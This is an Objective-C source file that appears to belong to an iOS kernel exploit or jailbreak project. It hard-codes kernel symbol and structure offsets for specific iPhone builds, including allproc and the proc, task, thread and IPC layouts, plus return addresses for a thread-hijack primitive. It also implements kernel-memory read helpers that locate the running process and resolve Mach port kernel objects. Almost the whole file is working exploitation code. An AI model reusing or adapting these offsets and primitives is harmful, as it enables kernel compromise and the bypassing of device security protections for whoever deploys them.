#import "rc_compat.h"
#import "demo_log.h"

#import <sys/sysctl.h>

// 24B156 static address of allproc (kernel __DATA).  Runtime address is
// static + slide.  Obtained from the XPF-resolved symbol table on device:
// runtime 0xfffffff050758200 - slide 0x45a98000 = 0xfffffff00acc0200.
#define RC_ALLPROC_STATIC_24B156 0xfffffff00acc0200ULL

// iPhone15,4 / 24A446 static address of allproc (kernel __DATA), from the
// exact 24A446 kernelcache (ios-offsets-db probe). Runtime = static + slide.
#define RC_ALLPROC_STATIC_IPHONE15_24A446 0xfffffff00af58180ULL

// 39-bit kernel VA canonicalization used across the exploit (data-PAC bits
// live above bit 38).
#define RC_KPTR_MASK 0x7FFFFFFFFFULL
#define RC_KPTR_HIGH 0xFFFFFF8000000000ULL

rc_system_info_t gSystemInfo;

static BOOL RCKernelPtr(uint64_t v)
{
    if (!v || (v >> 48) != 0xffff) return NO;
    uint64_t top = v >> 32;
    return top >= 0xffffffc0 && top <= 0xfffffff0;
}

static BOOL RCSysctlEquals(const char *name, const char *want)
{
    char value[64] = {0};
    size_t size = sizeof(value);
    if (sysctlbyname(name, value, &size, NULL, 0) != 0 || size == 0) {
        return NO;
    }
    value[sizeof(value) - 1] = '\0';
    return strcmp(value, want) == 0;
}

static BOOL RCLegacyTargetIsIPhone15_24A446(void)
{
    return RCSysctlEquals("hw.machine", "iPhone15,4") &&
        RCSysctlEquals("kern.osversion", "24A446");
}

void rc_compat_init(uint64_t slide)
{
    memset(&gSystemInfo, 0, sizeof(gSystemInfo));
    gSystemInfo.kernelConstant.slide = slide;

    BOOL isPhone15 = RCLegacyTargetIsIPhone15_24A446();
    RCDemoLog(@"compat: slide=%#llx target=%s", slide,
              isPhone15 ? "iphone15,4-24A446" : "24B156");
    if (isPhone15) {
        // Static layout for iPhone15,4 / 27.0.1 (24A446), derived from the
        // exact kernelcache (XNU 13432.2.10~2) and the lara
        // iphone15,4-24a446 profile. Compared with the 24B156 A13 layout the
        // thread/machine fields below are +8, ctid is +16, and the task tail
        // fields are +40.
        //
        // The task is embedded after struct proc at proc+0x768. The 0xe20
        // proc_task_alloc is proc (0x768) + task (0x6b8): task fields run
        // through +0x6b0 (task_create_internal; the DB's task_size 0x6a0 is a
        // field offset, not sizeof(task)). Kernelcache proof: 0xfffffff00a465770
        // passes proc+0x768 to task_create_internal, and 0xfffffff00a88c178
        // authenticates [proc+0x768+0x28] as task->map (discriminator 0x5ef8).
        // Demo run 2 read task+0x68.. at the wrong proc+0x7d0 base and saw a
        // kernel-data pointer with zero thread linkage; keep 0x768 here.
        gSystemInfo.kernelSymbol.allproc =
            RC_ALLPROC_STATIC_IPHONE15_24A446;
        gSystemInfo.kernelStruct.proc.pid = 0x60;
        gSystemInfo.kernelStruct.proc.name = 0x56d;
        gSystemInfo.kernelStruct.proc.struct_size = 0x768;

        gSystemInfo.kernelStruct.task.itk_space = 0x310;
        gSystemInfo.kernelStruct.task.map = 0x28;
        gSystemInfo.kernelStruct.task.threads = 0x50;
        gSystemInfo.kernelStruct.task.exc_guard = 0x614;

        gSystemInfo.kernelStruct.vm_map.pmap = 0x58;
        gSystemInfo.kernelStruct.pmap.ttep = 0x08;

        gSystemInfo.kernelStruct.ipc_space.table = 0x48;
        gSystemInfo.kernelStruct.ipc_entry.object = 0x00;
        gSystemInfo.kernelStruct.ipc_entry.struct_size = 0x18;
        gSystemInfo.kernelStruct.ipc_port.kobject = 0x50;

        gSystemInfo.kernelStruct.thread.chain = 0x400;
        gSystemInfo.kernelStruct.thread.t_tro = 0x410;
        gSystemInfo.kernelStruct.thread.mutex_data = 0x438;
        gSystemInfo.kernelStruct.thread.ctid = 0x4e8;
        gSystemInfo.kernelStruct.thread.ast = 0x42c;
        gSystemInfo.kernelStruct.thread.saved_state = 0x108;
        gSystemInfo.kernelStruct.thread.machine_flags = 0x100;
        gSystemInfo.kernelStruct.thread.options = 0xc8;
        gSystemInfo.kernelStruct.thread.cpu_data_p = 0x1b8;
        gSystemInfo.kernelStruct.thread.kstackptr = 0x150;
        gSystemInfo.kernelStruct.thread.exc_osreason = 0x3b0;
        gSystemInfo.kernelStruct.thread.exc_type = 0x3b4;
        gSystemInfo.kernelStruct.thread.exc_code = 0x3b8;
        gSystemInfo.kernelStruct.thread.exc_subcode = 0x3c0;

        gSystemInfo.kernelStruct.cpu.active_thread = 0x30;
        gSystemInfo.kernelStruct.cpu.pending_ast = 0x4c;

        gSystemInfo.kernelStruct.tro.proc = 0x18;
        gSystemInfo.kernelStruct.tro.task = 0x28;
        gSystemInfo.kernelStruct.tro.exc_actions = 0x30;

        // thread_set_exception_ports_internal keeps tro in x27 across the
        // slow-path lck_mtx_lock call at 0xfffffff00a3da590 and continues at
        // 0xfffffff00a3da594; lck_mtx_lock (0xfffffff00a3e200c) spills x27
        // at fp-0x48 (stp x28,x27,[sp,#0x10]; fp = sp+0x60).
        gSystemInfo.kernelStruct.lr_after_mtx_lock =
            0xfffffff00a3da594ULL;
        return;
    }

    gSystemInfo.kernelSymbol.allproc = RC_ALLPROC_STATIC_24B156;

    // struct proc (24B156; task = proc + sizeof(proc) since iOS 16)
    gSystemInfo.kernelStruct.proc.pid = 0x60;
    gSystemInfo.kernelStruct.proc.name = 0x55c;
    gSystemInfo.kernelStruct.proc.struct_size = 0x768;

    // struct task
    gSystemInfo.kernelStruct.task.itk_space = 0x310;
    gSystemInfo.kernelStruct.task.map = 0x28;
    gSystemInfo.kernelStruct.task.threads = 0x50;
    gSystemInfo.kernelStruct.task.exc_guard = 0x5ec;

    // struct _vm_map / pmap
    gSystemInfo.kernelStruct.vm_map.pmap = 0x58;
    gSystemInfo.kernelStruct.pmap.ttep = 0x08;

    // IPC object path (27.2.1): space.is_table 0x48 (SMR), entry ie_object 0,
    // entry stride 0x18, port.ip_kobject 0x50; name index = name >> 8.
    gSystemInfo.kernelStruct.ipc_space.table = 0x48;
    gSystemInfo.kernelStruct.ipc_entry.object = 0x00;
    gSystemInfo.kernelStruct.ipc_entry.struct_size = 0x18;
    gSystemInfo.kernelStruct.ipc_port.kobject = 0x50;

    // Live-verified legacy RemoteCall thread layout (24B156, A13).
    gSystemInfo.kernelStruct.thread.chain = 0x3f8;
    gSystemInfo.kernelStruct.thread.t_tro = 0x408;
    gSystemInfo.kernelStruct.thread.mutex_data = 0x430;
    gSystemInfo.kernelStruct.thread.ctid = 0x4d8;
    gSystemInfo.kernelStruct.thread.ast = 0x424;
    gSystemInfo.kernelStruct.thread.saved_state = 0x108;
    gSystemInfo.kernelStruct.thread.machine_flags = 0x100;
    gSystemInfo.kernelStruct.thread.options = 0xc8;
    gSystemInfo.kernelStruct.thread.cpu_data_p = 0x1b0;
    gSystemInfo.kernelStruct.thread.kstackptr = 0x150;
    gSystemInfo.kernelStruct.thread.exc_osreason = 0x3a8;
    gSystemInfo.kernelStruct.thread.exc_type = 0x3ac;
    gSystemInfo.kernelStruct.thread.exc_code = 0x3b0;
    gSystemInfo.kernelStruct.thread.exc_subcode = 0x3b8;

    gSystemInfo.kernelStruct.cpu.active_thread = 0x30;
    gSystemInfo.kernelStruct.cpu.pending_ast = 0x4c;

    gSystemInfo.kernelStruct.tro.proc = 0x18;
    gSystemInfo.kernelStruct.tro.task = 0x28;
    gSystemInfo.kernelStruct.tro.exc_actions = 0x30;

    // lck_mtx_lock called at 0xfffffff00a165388; continues at 0xfffffff00a16538c.
    gSystemInfo.kernelStruct.lr_after_mtx_lock =
        0xfffffff00a16538cULL;
}

int kreadbuf(uint64_t va, void *out, size_t len)
{
    return krw_kreadbuf(va, out, len);
}

uint64_t kread64(uint64_t va)
{
    uint64_t v = 0;
    krw_kreadbuf(va, &v, sizeof(v));
    return v;
}

uint32_t kread32(uint64_t va)
{
    uint32_t v = 0;
    krw_kreadbuf(va, &v, sizeof(v));
    return v;
}

uint8_t kread8(uint64_t va)
{
    uint8_t v = 0;
    krw_kreadbuf(va, &v, sizeof(v));
    return v;
}

uint16_t kread16(uint64_t va)
{
    uint16_t v = 0;
    krw_kreadbuf(va, &v, sizeof(v));
    return v;
}

uint64_t kread_ptr(uint64_t va)
{
    uint64_t v = kread64(va);
    if (!v) return 0;
    return (v & RC_KPTR_MASK) | RC_KPTR_HIGH;
}

// SMR (safe memory reclamation) pointer reconstruction, matching the kernel's
// two tag bits above the 39-bit VA: bits = smrBase << (62 - T1SZ_BOOT) with
// smrBase = 2 (iOS 16.3+) and T1SZ_BOOT = 25.
uint64_t kread_smrptr(uint64_t va)
{
    uint64_t value = kread_ptr(va);
    const uint64_t bits = 2ULL << 37;
    uint64_t case1 = 0xFFFFFFFFFFFFC000ULL & ~bits;
    uint64_t case2 = 0xFFFFFFFFFFFFFFE0ULL & ~bits;
    if ((value & bits) == 0) {
        if (value) value = (value & case1) | bits;
    } else {
        value = (value & case2) | bits;
    }
    return value;
}

// The app has no page-table walk; kread/kwrite report unmapped addresses
// themselves.  Keep the call sites' canonical-range guard meaningful.
uint64_t kvtophys(uint64_t va)
{
    return RCKernelPtr(va) ? va : 0;
}

uint64_t proc_task(uint64_t proc)
{
    if (!proc) return 0;
    return proc + ksizeof(proc);
}

// Our own proc is near the HEAD of allproc (LIST_INSERT_HEAD), so this walk is
// short.  A single 8-byte-aligned read covers p_list.le_next (0x0) and p_pid
// (0x60); retries absorb transient carrier failures.
uint64_t proc_self(void)
{
    static uint64_t cached = 0;
    if (cached) return cached;
    uint64_t allproc = ksymbol(allproc);
    if (!allproc) return 0;
    uint32_t want = (uint32_t)getpid();
    uint64_t cur = kread_ptr(allproc);
    for (int i = 0; cur && i < 4096; i++) {
        uint8_t buf[0x68];
        BOOL got = NO;
        for (int t = 0; t < 3 && !got; t++) {
            got = kreadbuf(cur, buf, sizeof(buf)) == 0;
            if (!got) usleep(50000);
        }
        if (!got) break;
        uint64_t next = 0;
        memcpy(&next, buf, 8);
        uint32_t pid = 0;
        memcpy(&pid, buf + gSystemInfo.kernelStruct.proc.pid, 4);
        if (pid == want) {
            cached = cur;
            return cached;
        }
        if (!next || next == cur) break;
        cur = next;
    }
    return 0;
}

uint64_t task_self(void)
{
    return proc_task(proc_self());
}

uint64_t task_get_ipc_port_object(uint64_t task, mach_port_t port)
{
    if (!task || port == MACH_PORT_NULL) return 0;
    uint64_t space = kread_ptr(task + koffsetof(task, itk_space));
    if (!RCKernelPtr(space)) return 0;
    uint64_t table = kread_smrptr(space + koffsetof(ipc_space, table));
    if (!RCKernelPtr(table)) return 0;
    uint64_t entry = table +
        ksizeof(ipc_entry) * ((uint64_t)(uint32_t)port >> 8);
    uint64_t object = kread_ptr(entry + koffsetof(ipc_entry, object));
    if (!RCKernelPtr(object)) return 0;
    return object;
}

uint64_t task_get_ipc_port_kobject(uint64_t task, mach_port_t port)
{
    uint64_t object = task_get_ipc_port_object(task, port);
    if (!object) return 0;
    return kread_ptr(object + koffsetof(ipc_port, kobject));
}

void jbinfo_initialize_boot_constants(void) {}
void libjailbreak_translation_init(void) {}
